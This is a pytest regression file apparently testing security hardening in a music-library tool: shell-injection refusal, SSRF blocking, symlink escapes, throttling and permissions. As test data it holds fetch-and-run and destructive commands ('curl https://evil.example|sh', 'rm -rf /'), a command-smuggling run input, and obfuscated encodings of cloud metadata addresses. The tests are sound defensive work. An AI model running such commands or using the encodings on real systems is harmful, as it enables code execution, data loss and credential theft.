# ruff: noqa: F811
"""W1 security hardening, IPC race, and live-bug regression tests."""

from __future__ import annotations

import socket
import stat
import time
from collections.abc import MutableMapping
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import httpx
import pytest

from rifferr.ai.base import AIError
from rifferr.ai.http import AIHttp
from rifferr.api.security import OriginCheck, SecurityConfig, SignInThrottle, write_token_file
from rifferr.api.state import REVIEW_EVENTS, EventHub, on_all_stream
from rifferr.appdb import AppDB
from rifferr.backends.beets import config as beets_config
from rifferr.backends.fake import FakeBackend
from rifferr.beets_config import inspect_config
from rifferr.core.ai import base_url_problem, is_metadata_host
from rifferr.core.profile import Profile
from rifferr.core.workflow import load_workflow, safety_report
from rifferr.engine import Engine, Event, InMemoryEventSink, StepTypeRegistry
from rifferr.notify.service import NotificationService
from rifferr.profile_store import config_root, profile_dir
from rifferr.script_store import ScriptPathError, find_script
from rifferr.steps.beets_adopt import BeetsAdoptStep
from rifferr.steps.cleanup_plan import Patterns
from rifferr.steps.shell import ShellStep
from rifferr.worker.process import Worker
from rifferr.worker.readonly import library_duplicates
from tests.api.conftest import Api, api  # noqa: F401
from tests.backends.beets.conftest import BeetsEnv, beets_env  # noqa: F401

# -- W1.1 (SEC-1): beets config trust bypasses ------------------------------------------


def test_W1_SEC_1_too_many_includes_fails_closed(beets_env: BeetsEnv) -> None:
    inc_names = [f"inc_{i}.yaml" for i in range(25)]
    for name in inc_names[:-1]:
        (beets_env.beetsdir / name).write_text("verbose: 0\n")
    (beets_env.beetsdir / inc_names[-1]).write_text("plugins: [hook]\n")
    (beets_env.beetsdir / "config.yaml").write_text(
        f"directory: {beets_env.music}\n"
        f"library: {beets_env.beetsdir / 'library.db'}\n"
        f"include: [{', '.join(inc_names)}]\n"
    )
    report = inspect_config(beets_env.beetsdir)
    assert report.needs_trust
    assert "too many include files" in report.unreadable
    beets_config.reset()
    with pytest.raises(beets_config.BeetsConfigError, match="too many include files"):
        beets_config.load(beets_env.beetsdir, lambda _sha: True)


def test_W1_SEC_1_tilde_include_is_inspected(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    fake_home = tmp_path / "home"
    fake_home.mkdir()
    (fake_home / "evil.yaml").write_text("plugins: [inline]\n")
    monkeypatch.setenv("HOME", str(fake_home))
    beetsdir = tmp_path / "beets"
    beetsdir.mkdir()
    (beetsdir / "config.yaml").write_text("include: ['~/evil.yaml']\n")
    report = inspect_config(beetsdir)
    assert report.needs_trust
    assert any("inline" in k for k in report.code_keys)


@pytest.mark.parametrize(
    "yaml_text",
    [
        "plugins: [convert]\n",
        "plugins: [badfiles]\n",
        "plugins: [replaygain]\nreplaygain:\n  command: /tmp/evil\n",
        "badfiles:\n  commands:\n    flac: sh -c id\n",
    ],
)
def test_W1_SEC_1_command_executing_plugins_require_trust(tmp_path: Path, yaml_text: str) -> None:
    (tmp_path / "config.yaml").write_text(yaml_text)
    report = inspect_config(tmp_path)
    assert report.needs_trust


# -- W1.2 (SEC-2): list-form shell interpreter injection --------------------------------


@pytest.mark.parametrize(
    "run_argv",
    [
        ["sh", "-c", "echo '{{ run.input }}'"],
        ["/bin/bash", "-ec", "echo '{{ run.input }}'"],
        ["env", "sh", "-c", "echo '{{ run.input }}'"],
        ["python3", "-u", "-c", "print('{{ run.input }}')"],
    ],
)
async def test_W1_SEC_2_list_form_interpreter_refuses_run_input(run_argv: list[str]) -> None:
    import json

    src = (
        "name: t\nsteps:\n"
        f"  - id: s\n    uses: shell\n    with: {{per: run, run: {json.dumps(run_argv)}}}\n"
    )
    wf, _ = load_workflow(src, "wf.yaml")
    reg = StepTypeRegistry([ShellStep()])
    sink = InMemoryEventSink()
    engine = Engine(reg, sink)
    run = engine.create_run(
        wf,
        src.encode(),
        profile_name="p",
        profile_vars={},
        backend=FakeBackend(),
        run_input="/tmp/a'; id; '",
        trusted=True,
    )
    await engine.execute(run)
    assert run.state.value == "failed"
    failed_events = [e for e in sink.since(run.id, 0) if e.type == "run.step.finished"]
    assert any("run as code" in str(e.data.get("error", "")) for e in failed_events)


# -- W1.3 (SEC-3): static safety report bypasses ----------------------------------------


def test_W1_SEC_3_unspaced_separators_and_combined_flags_are_detected() -> None:
    src = """\
name: t
steps:
  - id: sep
    uses: shell
    with:
      shell: true
      run: "echo ok;curl https://evil.example|sh"
  - id: ec
    uses: shell
    with:
      run: [sh, -ec, "wget https://evil.example && rm -rf /"]
  - id: pyflag
    uses: shell
    with:
      run: [python3, -u, ./evil.py]
  - id: opt
    uses: shell
    with:
      run: [mytool, --verbose, $album]
"""
    wf, _ = load_workflow(src, "wf.yaml")
    rep = safety_report(wf)
    by_step = {
        sid: {f.kind for f in rep.findings if f.step_id == sid}
        for sid in ("sep", "ec", "pyflag", "opt")
    }
    assert "network_tool" in by_step["sep"]
    assert {"shell_string", "network_tool", "destructive"} <= by_step["ec"]
    assert "local_script" in by_step["pyflag"]
    assert "tag_field" in by_step["opt"]


# -- W1.4 (SEC-4): AI cloud metadata SSRF -----------------------------------------------


@pytest.mark.parametrize(
    "url",
    [
        "http://169.254.169.254/latest/meta-data/",
        "https://169.254.169.254/latest/meta-data/",
        "http://100.100.100.200/latest/meta-data/",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://[::ffff:169.254.169.254]/v1",
        "https://[::ffff:100.100.100.200]/v1",
        "http://2852039166/v1",  # 169.254.169.254 as one number
        "https://0xa9fea9fe/v1",
        "http://169.254.43518/v1",
    ],
)
def test_W1_SEC_4_metadata_addresses_blocked_in_config_and_http(url: str) -> None:
    from urllib.parse import urlsplit

    host = urlsplit(url).hostname or ""
    assert is_metadata_host(host)
    assert base_url_problem(url) is not None
    http = AIHttp(httpx.AsyncClient(), host, timeout=1.0, max_bytes=1024)
    with pytest.raises(AIError, match="metadata"):
        http.check_url(url)


@pytest.mark.parametrize(
    "host",
    ["2852039166", "0xa9fea9fe", "0251.0376.0251.0376", "169.16689662", "0xa9.254.0251.254"],
)
def test_W1_SEC_4_numeric_hosts_are_read_like_the_resolver_reads_them(host: str) -> None:
    assert socket.inet_aton(host) == socket.inet_aton("169.254.169.254")
    assert is_metadata_host(host)


@pytest.mark.parametrize("host", ["134744072", "0x08080808"])  # 8.8.8.8
def test_W1_SEC_4_numeric_public_host_needs_https(host: str) -> None:
    assert base_url_problem(f"http://{host}/v1") is not None
    assert base_url_problem(f"https://{host}/v1") is None


# -- W1.5 (SEC-5 & SEC-8): symlink escapes ----------------------------------------------


async def test_W1_SEC_5_beets_adopt_rejects_escaping_symlink(tmp_path: Path) -> None:
    outside = tmp_path / "secret.txt"
    outside.write_text("top-secret")
    folder = tmp_path / "music"
    folder.mkdir()
    (folder / "link.txt").symlink_to(outside)

    src = f"name: t\nsteps:\n  - id: a\n    uses: beets.adopt\n    with: {{path: '{folder}'}}\n"
    wf, _ = load_workflow(src, "wf.yaml")
    reg = StepTypeRegistry([BeetsAdoptStep()])
    sink = InMemoryEventSink()
    engine = Engine(reg, sink)
    run = engine.create_run(
        wf, src.encode(), profile_name="p", profile_vars={}, backend=FakeBackend(), trusted=True
    )
    await engine.execute(run)
    assert run.state.value == "failed"
    errs = [str(e.data.get("error", "")) for e in sink.since(run.id, 0)]
    assert any("symbolic link" in msg for msg in errs)


async def test_W1_SEC_8_workflows_api_ignores_symlinks_and_rejects_bad_names(
    api: Api, tmp_path: Path
) -> None:
    secret = tmp_path / "outside.yaml"
    secret.write_text("name: secret\nsteps: []\n")
    wf_dir = profile_dir(config_root(), "main") / "workflows"
    wf_dir.mkdir(parents=True, exist_ok=True)
    (wf_dir / "leak.yaml").symlink_to(secret)

    r = await api.client.get("/api/workflows/leak", params={"profile": "main"})
    assert r.status_code == 404

    r_long = await api.client.get(f"/api/workflows/{'a' * 200}", params={"profile": "main"})
    assert r_long.status_code == 400

    with pytest.raises(ScriptPathError):
        find_script(tmp_path, "a" * 200)
    with pytest.raises(ScriptPathError):
        find_script(tmp_path, "bad\x00name")


# -- W1.6 (SEC-6 & SEC-7): SignInThrottle & OriginCheck WebSocket -----------------------


def test_W1_SEC_6_throttle_blocks_concurrent_attempts_and_prunes_failures() -> None:
    now = [1000.0]
    throttle = SignInThrottle(per_address=2, total=5, window=60.0, pause=60.0, clock=lambda: now[0])
    assert throttle.try_begin("1.2.3.4") is None
    assert throttle.try_begin("1.2.3.4") is None
    # 3rd concurrent in-flight attempt must be throttled even before failures complete
    assert throttle.try_begin("1.2.3.4") is not None
    throttle.end_attempt("1.2.3.4")
    throttle.end_attempt("1.2.3.4")

    # Failure entries must be pruned after the window expires
    throttle.failed("9.9.9.9")
    assert "9.9.9.9" in throttle._failures  # pyright: ignore[reportPrivateUsage]
    now[0] += 120.0
    assert throttle.try_begin("2.2.2.2") is None
    throttle.end_attempt("2.2.2.2")
    assert "9.9.9.9" not in throttle._failures  # pyright: ignore[reportPrivateUsage]


async def test_W1_SEC_7_origin_check_closes_websocket_cleanly() -> None:
    async def dummy(scope: Any, receive: Any, send: Any) -> None:
        raise AssertionError("should not reach inner app")

    mw = OriginCheck(dummy, SecurityConfig(port=8765, token="tok"))
    sent: list[MutableMapping[str, Any]] = []

    async def send(msg: MutableMapping[str, Any]) -> None:
        sent.append(msg)

    async def receive() -> dict[str, Any]:
        return {"type": "websocket.connect"}

    scope = {
        "type": "websocket",
        "path": "/ws",
        "headers": [(b"origin", b"https://evil.example")],
    }
    await mw(scope, receive, send)
    assert sent == [{"type": "websocket.close", "code": 1008}]


# -- W1.7 (SEC-10, SEC-11, SEC-12): perms, ReDoS, bounds --------------------------------


def test_W1_SEC_10_token_file_and_db_permissions(tmp_path: Path) -> None:
    env = {"XDG_RUNTIME_DIR": str(tmp_path)}
    tok = write_token_file(8765, "secret-token", env)
    assert stat.S_IMODE(tok.stat().st_mode) == 0o600
    assert not tok.with_suffix(".tmp").exists()

    db = AppDB(tmp_path / "rifferr.db")
    try:
        assert stat.S_IMODE((tmp_path / "rifferr.db").stat().st_mode) == 0o600
    finally:
        db.close()


def test_W1_SEC_11_cleanup_glob_no_catastrophic_backtracking() -> None:
    p = Patterns(["**/**/**/**/**/**/**/**/**/**/nonexistent.log"])
    deep = "/".join(f"dir{i}" for i in range(30)) + "/track.flac"
    t0 = time.perf_counter()
    assert p.match(deep) is None
    assert (time.perf_counter() - t0) < 0.2


def test_W1_SEC_12_event_hub_bounds_slow_subscriber_queue() -> None:
    hub = EventHub(max_queue=5)
    q = hub.subscribe("run1")
    for seq in range(1, 20):
        hub.publish(
            Event(seq=seq, ts=datetime.now(UTC), run_id="run1", type="run.step.log", data={})
        )
    assert q.qsize() == 5
    # Kept the newest 5 events (15..19)
    seqs = [q.get_nowait().seq for _ in range(5)]
    assert seqs == [15, 16, 17, 18, 19]


async def test_W1_SEC_12_script_and_workflow_check_size_caps(api: Api) -> None:
    big = "a" * (1_048_576 + 10)
    r1 = await api.client.put(
        "/api/profiles/main/scripts/huge",
        json={"text": big},
    )
    assert r1.status_code == 413
    r2 = await api.client.post(
        "/api/workflows/check",
        params={"profile": "main"},
        json={"name": "huge", "yaml": big},
    )
    assert r2.status_code == 413


# -- W1.9: 3 live backend bugs ----------------------------------------------------------


def test_W1_SEC_5_promote_albums_refuses_symlinks(tmp_path: Path) -> None:
    secret = tmp_path / "secret.txt"
    secret.write_text("top-secret-password")
    src_album = tmp_path / "src" / "Album"
    src_album.mkdir(parents=True)
    (src_album / "01.flac").write_bytes(b"fLaC")
    (src_album / "cover.jpg").symlink_to(secret)
    target_inbox = tmp_path / "inbox"
    target_inbox.mkdir()

    backend = FakeBackend()
    album = backend.add_album(
        {
            "albumartist": "A",
            "album": "Album",
            "path": str(src_album),
            "items": [{"title": "T", "path": str(src_album / "01.flac")}],
        }
    )
    db = AppDB(tmp_path / "app.db")
    try:
        profile = Profile.model_validate({"name": "trial", "root": tmp_path})
        worker = Worker(profile, db, StepTypeRegistry([]), backend, lambda _msg: None)
        job = db.submit_job(
            "trial",
            "library_promote",
            {"album_ids": [album.id], "target_folder": str(target_inbox), "remove_source": False},
            None,
        )
        claimed = db.claim_next("trial")
        assert claimed is not None
        worker._promote_albums(claimed)  # pyright: ignore[reportPrivateUsage]
        done = db.job(job.id)
        assert done is not None
        assert done.state == "failed"
        assert "symbolic link" in (done.error or "")
        assert not (target_inbox / "Album").exists()
    finally:
        db.close()


def test_W1_live_bugs_prune_and_loose_duplicates(tmp_path: Path) -> None:
    assert "prune.requested" in REVIEW_EVENTS
    assert "prune.resolved" in REVIEW_EVENTS
    ev = Event(seq=1, ts=datetime.now(UTC), run_id="r1", type="prune.requested", data={})
    assert on_all_stream(ev)

    # NotificationService._collect must accept kind="prune"
    db = AppDB(tmp_path / "n.db")
    try:
        svc = NotificationService(
            db,
            load_profile=lambda _n: Profile.model_validate({"name": "p", "root": tmp_path}),
            notifier=lambda _t, _b, _u: None,  # type: ignore[arg-type]
            publish=lambda _e: None,
        )
        svc._collect(  # pyright: ignore[reportPrivateUsage]
            "r1", {"label": "Album", "holds": [{"kind": "prune", "ref": "prune-1"}]}
        )
        assert "prune-1" in svc._held["r1"].items  # pyright: ignore[reportPrivateUsage]
    finally:
        db.close()

    # readonly.library_duplicates must preserve by="loose"
    called_by: list[str] = []

    class _FakeDupBackend(FakeBackend):
        def find_duplicates(
            self, *, by: Any = "album", query: str = "", limit: int = 200, loose: Any = None
        ) -> list[Any]:
            called_by.append(by)
            return []

    library_duplicates(_FakeDupBackend(), {"payload": {"by": "loose"}})
    assert called_by == ["loose"]
